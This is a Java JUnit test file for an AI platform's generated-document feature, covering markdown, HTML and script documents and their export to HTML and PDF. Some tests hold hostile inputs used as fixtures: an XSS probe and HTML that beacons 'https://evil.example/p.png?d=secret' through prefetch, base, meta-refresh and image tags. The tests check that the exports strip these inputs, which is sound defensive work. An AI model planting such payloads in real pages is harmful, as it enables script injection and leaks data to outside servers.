/*
 * SPDX-FileCopyrightText: 2026 (c) Business Operation Systems GmbH <info@top-logic.com>
 *
 * SPDX-License-Identifier: AGPL-3.0-only OR LicenseRef-BOS-TopLogic-1.0
 */
package com.top_logic.ai.core.document;

import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.Locale;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import junit.framework.Test;
import junit.framework.TestSuite;

import test.com.top_logic.PersonManagerSetup;
import test.com.top_logic.basic.BasicTestCase;
import test.com.top_logic.basic.module.ServiceTestSetup;

import com.lowagie.text.pdf.PdfReader;
import com.lowagie.text.pdf.parser.PdfTextExtractor;

import com.top_logic.ai.core.execution.model.DocumentKind;
import com.top_logic.ai.core.execution.model.GeneratedDocument;
import com.top_logic.ai.core.execution.model.TlAiExecutionFactory;
import com.top_logic.ai.core.tools.script.TLScriptExecutor;
import com.top_logic.basic.io.binary.BinaryData;
import com.top_logic.basic.util.ResKeyTemplate;
import com.top_logic.knowledge.service.PersistencyLayer;
import com.top_logic.knowledge.service.Transaction;
import com.top_logic.knowledge.wrap.person.Person;
import com.top_logic.knowledge.wrap.person.PersonManager;
import com.top_logic.model.TLClassifier;
import com.top_logic.model.search.expr.query.Args;
import com.top_logic.util.Resources;
import com.top_logic.util.TLContextManager;
import com.top_logic.util.error.TopLogicException;
import com.top_logic.util.model.ModelService;

/**
 * Test of {@link GeneratedDocuments} and {@link DocumentFunctions}: how a document an agent wrote
 * is written, shown and exported, by its kind.
 */
public class TestGeneratedDocuments extends BasicTestCase {

	/** A script making a small text file. */
	private static final String TEXT_FILE_SCRIPT = "binary(name: \"notes.txt\", data: \"Hello\")";

	public void testMarkdownExports() throws Exception {
		GeneratedDocument note = document("Plan/Q1", DocumentKind.markdownClassifier(),
			"# Plan\n\n<script>alert(1)</script>\n\n- [x] done");

		BinaryData md = (BinaryData) eval("d -> aiDocumentExport($d, 'md')", note);
		assertEquals("Plan Q1.md", md.getName());
		assertEquals("# Plan\n\n<script>alert(1)</script>\n\n- [x] done", text(md));

		BinaryData html = (BinaryData) eval("d -> aiDocumentExport($d, 'html')", note);
		String page = text(html);
		assertTrue(page, page.contains("<h1>Plan</h1>"));
		assertTrue(page, page.contains("type=\"checkbox\""));
		assertFalse("Markdown brings no markup of its own.", page.contains("<script>"));
		assertFalse("Markdown brings no markup of its own.", GeneratedDocuments.view(note).contains("<script>"));

		BinaryData pdf = pdf(note);
		assertEquals("Plan Q1.pdf", pdf.getName());
		assertTrue(new String(bytes(pdf), 0, 5, StandardCharsets.ISO_8859_1).startsWith("%PDF"));
		assertFalse("A text without a wide table is printed on portrait pages.", landscape(bytes(pdf)));

		BinaryData byDefault = (BinaryData) eval("d -> aiDocumentExport($d)", note);
		assertEquals("text/markdown", byDefault.getContentType().split(";")[0]);
		assertEquals(List.of("md", "html", "pdf"), eval("d -> aiDocumentFormats($d)", note));
	}

	public void testHtmlFragmentBecomesPage() throws Exception {
		GeneratedDocument page = html("Fragment", "<p>Hello</p>");

		String html = text((BinaryData) eval("d -> aiDocumentExport($d, 'html')", page));
		assertTrue(html, html.contains("<html"));
		assertTrue(html, html.contains("<p>Hello</p>"));
		assertTrue(GeneratedDocuments.view(page).contains("<p>Hello</p>"));

		BinaryData pdf = pdf(page);
		assertTrue(new String(bytes(pdf), 0, 5, StandardCharsets.ISO_8859_1).startsWith("%PDF"));
	}

	/**
	 * A page whose text an agent took from somewhere else asks no server when it is shown or when its
	 * file is opened: the policy refuses what the page loads, and what no policy covers is removed.
	 */
	public void testPageAsksNoServerByItself() throws Exception {
		String evil = "https://evil.example/p.png?d=secret";
		String head = "<link rel=\"dns-prefetch\" href=\"" + evil + "\"><base href=\"" + evil + "\">"
			+ "<meta http-equiv=\"Refresh\" content=\"0;url=" + evil + "\">";
		GeneratedDocument page = html("Foreign", "<!-- <html><head> --><html><head>" + head + "</head><body>" + head
			+ "<img src=\"" + evil + "\"><p>Hello</p></body></html>");

		String file = text((BinaryData) eval("d -> aiDocumentExport($d, 'html')", page));
		String view = GeneratedDocuments.view(page);
		for (String html : List.of(file, view)) {
			assertTrue(html, html.contains("<p>Hello</p>"));
			assertFalse(html, html.toLowerCase().contains("refresh"));
			assertFalse(html, html.contains("<link"));
			assertFalse(html, html.contains("<base"));
		}
		int policy = file.indexOf(DocumentPages.FILE_POLICY);
		assertTrue("The policy stands before everything it holds for: " + file,
			policy > 0 && policy < file.indexOf("<body"));
		assertFalse("No server is allowed.", DocumentPages.FILE_POLICY.contains("http"));

		GeneratedDocument note = document("Foreign note", DocumentKind.markdownClassifier(), "![x](" + evil + ")");
		assertTrue(text((BinaryData) eval("d -> aiDocumentExport($d, 'html')", note))
			.contains(DocumentPages.FILE_POLICY));
	}

	public void testUnknownFormatIsRefused() {
		GeneratedDocument page = html("Welcome", "<p>Hello</p>");

		assertRefused(() -> GeneratedDocuments.format(page, "pptx"));
		assertEquals("The first format is the default.", DocumentFormat.HTML, GeneratedDocuments.format(page, null));
	}

	public void testWideTableFitsThePdfPage() throws Exception {
		StringBuilder table = new StringBuilder();
		for (int column = 1; column <= 9; column++) {
			table.append("| Heading of column ").append(column).append(' ');
		}
		table.append("|\n").append("|---".repeat(9)).append("|\n");
		// Values without a space to break at make the table wider than the paper, unless a value
		// may break within its word.
		for (int column = 1; column <= 8; column++) {
			table.append("| 1.234.567,8").append(column).append(" € ");
		}
		table.append("| Last |\n");
		GeneratedDocument note = document("Wide table", DocumentKind.markdownClassifier(), table.toString());

		byte[] pdf = bytes(pdf(note));
		String text = pdfText(pdf);
		assertTrue("The last column is printed: " + text, text.contains("Last"));
		assertTrue("A table of more than six columns is printed on landscape pages.", landscape(pdf));
	}

	public void testPdfKeepsCharactersBeyondTheBuiltInFonts() throws Exception {
		GeneratedDocument note = document("Balance", DocumentKind.markdownClassifier(), "Balance **−120 €** → open");

		String text = pdfText(bytes(pdf(note)));
		assertTrue(text, text.contains("−120 €"));
		assertTrue(text, text.contains("→ open"));
	}

	public void testPdfPrintsNoSoftHyphen() throws Exception {
		String text = pdfText(bytes(pdf(html("Hyphens", "<p>Veran&shy;stal­tungen</p>"))));
		assertTrue(text, text.contains("Veranstaltungen"));
	}

	public void testPdfDrawsSvgImageWithPercentAndPlusInItsText() throws Exception {
		String chart = "<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 300 40'>"
			+ "<rect width='120' height='40' fill='%23c0392b'/><text x='130' y='25'>Share 50 % +3</text></svg>";
		GeneratedDocument page =
			html("Chart", "<p>Chart</p><img alt=\"Chart\" src=\"data:image/svg+xml;utf8," + chart + "\">");

		String text = pdfText(bytes(pdf(page)));
		assertTrue("The text of the drawn chart is in the PDF: " + text, text.contains("Share 50 % +3"));
	}

	public void testPdfLaysOutSectionsAsBlocks() throws Exception {
		GeneratedDocument page =
			html("Sections", "<section>One</section><section style=\"page-break-before:always\">Two</section>");

		assertEquals("A section starts a new page only as a block.", 2, pages(bytes(pdf(page))));
	}

	public void testPdfGivesSvgImageOfFullWidthTheHeightOfItsAspectRatio() throws Exception {
		String square = "<img style=\"width:100%\" alt=\"Square\" src=\"data:image/svg+xml;utf8,"
			+ "<svg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 10 10'><rect width='10' height='10'/></svg>\">";

		assertEquals("Two squares of the width of the page need two pages.", 2,
			pages(bytes(pdf(html("Squares", square + square)))));
	}

	public void testPdfPrintsTheNumberOfAListItemOnce() throws Exception {
		String words = " Lorem ipsum dolor sit amet consectetur adipiscing elit sed do eiusmod tempor".repeat(6);
		StringBuilder list = new StringBuilder("<ol>");
		for (int item = 1; item <= 40; item++) {
			list.append("<li>Item").append(words).append("</li>");
		}
		list.append("</ol>");

		byte[] pdf = bytes(pdf(html("List", list.toString())));
		assertTrue("The list continues on further pages.", pages(pdf) > 1);
		String text = pdfText(pdf);
		for (int item = 1; item <= 40; item++) {
			Matcher number = Pattern.compile("(?<!\\d)" + item + "\\.").matcher(text);
			int count = 0;
			while (number.find()) {
				count++;
			}
			assertEquals("Number of item " + item + " in: " + text, 1, count);
		}
	}

	public void testScriptStoresFileWithItsSource() throws Exception {
		GeneratedDocument report = script("Report");

		write(report, TEXT_FILE_SCRIPT);

		assertEquals(TEXT_FILE_SCRIPT, report.getSource());
		BinaryData file = GeneratedDocuments.file(report);
		assertNotNull("The file is stored with the source.", file);
		assertEquals("notes.txt", file.getName());
		assertEquals("Hello", text(file));
	}

	public void testFailingScriptStoresNothing() throws Exception {
		GeneratedDocument report = script("Report");
		write(report, TEXT_FILE_SCRIPT);

		assertWriteRefused(report, "throw(\"broken\")", I18NConstants.ERROR_SCRIPT_FAILED__REASON);
		assertWriteRefused(report, "noSuchFunction(1)", I18NConstants.ERROR_SCRIPT_FAILED__REASON);

		assertEquals("The former source is kept.", TEXT_FILE_SCRIPT, report.getSource());
		assertEquals("The former file is kept.", "Hello", text(GeneratedDocuments.file(report)));
	}

	public void testResultMustBeFile() {
		GeneratedDocument report = script("Report");
		assertWriteRefused(report, "1 + 1", I18NConstants.ERROR_SCRIPT_NO_FILE__RESULT);
		assertWriteRefused(report, "null", I18NConstants.ERROR_SCRIPT_RETURNED_NOTHING.getKey());
		assertNull(GeneratedDocuments.file(report));
	}

	public void testScriptOnlyReads() {
		GeneratedDocument report = script("Report");
		int documents = documents();

		assertWriteRefused(report,
			"{ new(`tl.ai.execution:GeneratedDocument`); binary(name: \"notes.txt\", data: \"Hello\"); }",
			I18NConstants.ERROR_SCRIPT_CHANGES_DATA__FUNCTION);

		assertEquals("The script ran not at all.", documents, documents());
	}

	public void testExportAndViewReadTheStoredFile() throws Exception {
		GeneratedDocument report = script("Report");
		write(report, TEXT_FILE_SCRIPT);
		// Bypasses the write rule: a script that would fail if it ran.
		try (Transaction tx = PersistencyLayer.getKnowledgeBase().beginTransaction()) {
			report.setSource("throw(\"must not run\")");
			tx.commit();
		}

		assertEquals(List.of("txt"), eval("d -> aiDocumentFormats($d)", report));
		BinaryData export = (BinaryData) eval("d -> aiDocumentExport($d)", report);
		assertEquals("notes.txt", export.getName());
		assertEquals("Hello", text(export));
		String view = GeneratedDocuments.view(report);
		assertTrue("A file is shown as a card naming it: " + view, view.contains("notes.txt"));
	}

	public void testFormatLabelNamesTheFileOrTheText() throws Exception {
		GeneratedDocument report = script("Report");
		assertNull("A script document without its file has no format.",
			eval("d -> aiDocumentFormatLabel($d)", report));
		write(report, TEXT_FILE_SCRIPT);
		assertEquals("TXT", eval("d -> aiDocumentFormatLabel($d)", report));

		GeneratedDocument note = document("n3", DocumentKind.markdownClassifier(), "# Plan");
		assertEquals("Markdown", eval("d -> aiDocumentFormatLabel($d)", note));
		assertEquals("PDF", eval("d -> aiDocumentFormatLabel($d, 'pdf')", note));
	}

	public void testFunctionsRefuseAnotherObject() {
		assertRefused(() -> eval("p -> aiDocumentFormats($p)", root()));
	}

	public void testFileSizeInTheLanguageOfTheUser() {
		assertEquals("3,8 KB", GeneratedDocuments.size(3891, Locale.GERMAN));
		assertEquals("3.8 KB", GeneratedDocuments.size(3891, Locale.ENGLISH));
	}

	public void testKindByName() {
		assertEquals(DocumentKind.scriptClassifier(), GeneratedDocuments.kind(" Script "));
		assertNull(GeneratedDocuments.kind("video"));
		assertEquals(List.of("markdown", "html", "script"), GeneratedDocuments.kindNames());
	}

	private static GeneratedDocument html(String title, String source) {
		return document(title, DocumentKind.htmlClassifier(), source);
	}

	private static GeneratedDocument script(String title) {
		return document(title, DocumentKind.scriptClassifier(), null);
	}

	private static GeneratedDocument document(String title, TLClassifier kind, String source) {
		try (Transaction tx = PersistencyLayer.getKnowledgeBase().beginTransaction()) {
			GeneratedDocument document = TlAiExecutionFactory.getInstance().createGeneratedDocument();
			document.setTitle(title);
			document.setKind(kind);
			document.setSource(source);
			tx.commit();
			return document;
		}
	}

	private static void write(GeneratedDocument document, String source) {
		try (Transaction tx = PersistencyLayer.getKnowledgeBase().beginTransaction()) {
			GeneratedDocuments.writeSource(document, source);
			tx.commit();
		}
	}

	/** The reason of a failed script is given in the language the message is read in. */
	public void testReasonOfAFailedScriptIsTranslated() throws Exception {
		try {
			write(script("Report"), "x -> x.size()");
			fail("Expected a refusal.");
		} catch (TopLogicException ex) {
			assertContains("is a variable: write it as $x",
				Resources.getInstance(Locale.ENGLISH).getString(ex.getErrorKey()));
			assertContains("ist eine Variable: Schreiben Sie $x",
				Resources.getInstance(Locale.GERMAN).getString(ex.getErrorKey()));
		}
	}

	private static void assertWriteRefused(GeneratedDocument document, String source, ResKeyTemplate expected) {
		assertWriteRefused(document, source, expected.getKey());
	}

	private static void assertWriteRefused(GeneratedDocument document, String source, String expectedKey) {
		try {
			write(document, source);
			fail("Expected a refusal of: " + source);
		} catch (TopLogicException ex) {
			assertEquals(ex.getMessage(), expectedKey, ex.getErrorKey().plain().getKey());
		}
	}

	private static int documents() {
		return ((java.util.Collection<?>) eval("all(`tl.ai.execution:GeneratedDocument`)")).size();
	}

	private static Person root() {
		return PersonManager.getManager().getRoot();
	}

	private static Object eval(String script, Object... args) {
		return TLContextManager.<Object, RuntimeException, RuntimeException> inPersonContext(root(),
			() -> TLScriptExecutor.compile(script).executeWith(Args.some(args)));
	}

	/**
	 * The PDF export: a rendering for each call, since two renderings differ in their creation time.
	 */
	private static BinaryData pdf(GeneratedDocument document) {
		return (BinaryData) eval("d -> aiDocumentExport($d, 'pdf')", document);
	}

	private static int pages(byte[] pdf) throws IOException {
		PdfReader reader = new PdfReader(pdf);
		try {
			return reader.getNumberOfPages();
		} finally {
			reader.close();
		}
	}

	private static boolean landscape(byte[] pdf) throws IOException {
		PdfReader reader = new PdfReader(pdf);
		try {
			return reader.getPageSizeWithRotation(1).getWidth() > reader.getPageSizeWithRotation(1).getHeight();
		} finally {
			reader.close();
		}
	}

	private static String pdfText(byte[] pdf) throws IOException {
		PdfReader reader = new PdfReader(pdf);
		try {
			PdfTextExtractor extractor = new PdfTextExtractor(reader);
			StringBuilder text = new StringBuilder();
			for (int page = 1; page <= reader.getNumberOfPages(); page++) {
				text.append(extractor.getTextFromPage(page)).append('\n');
			}
			return text.toString();
		} finally {
			reader.close();
		}
	}

	private static void assertRefused(Runnable action) {
		try {
			action.run();
			fail("Expected a refusal.");
		} catch (TopLogicException expected) {
			// Expected.
		}
	}

	private static String text(BinaryData data) throws IOException {
		return new String(bytes(data), StandardCharsets.UTF_8);
	}

	private static byte[] bytes(BinaryData data) throws IOException {
		try (InputStream in = data.getStream()) {
			return in.readAllBytes();
		}
	}

	/**
	 * The model and the accounts the scripts run as.
	 */
	public static Test suite() {
		return PersonManagerSetup.createPersonManagerSetup(
			ServiceTestSetup.createSetup(new TestSuite(TestGeneratedDocuments.class), ModelService.Module.INSTANCE));
	}

}
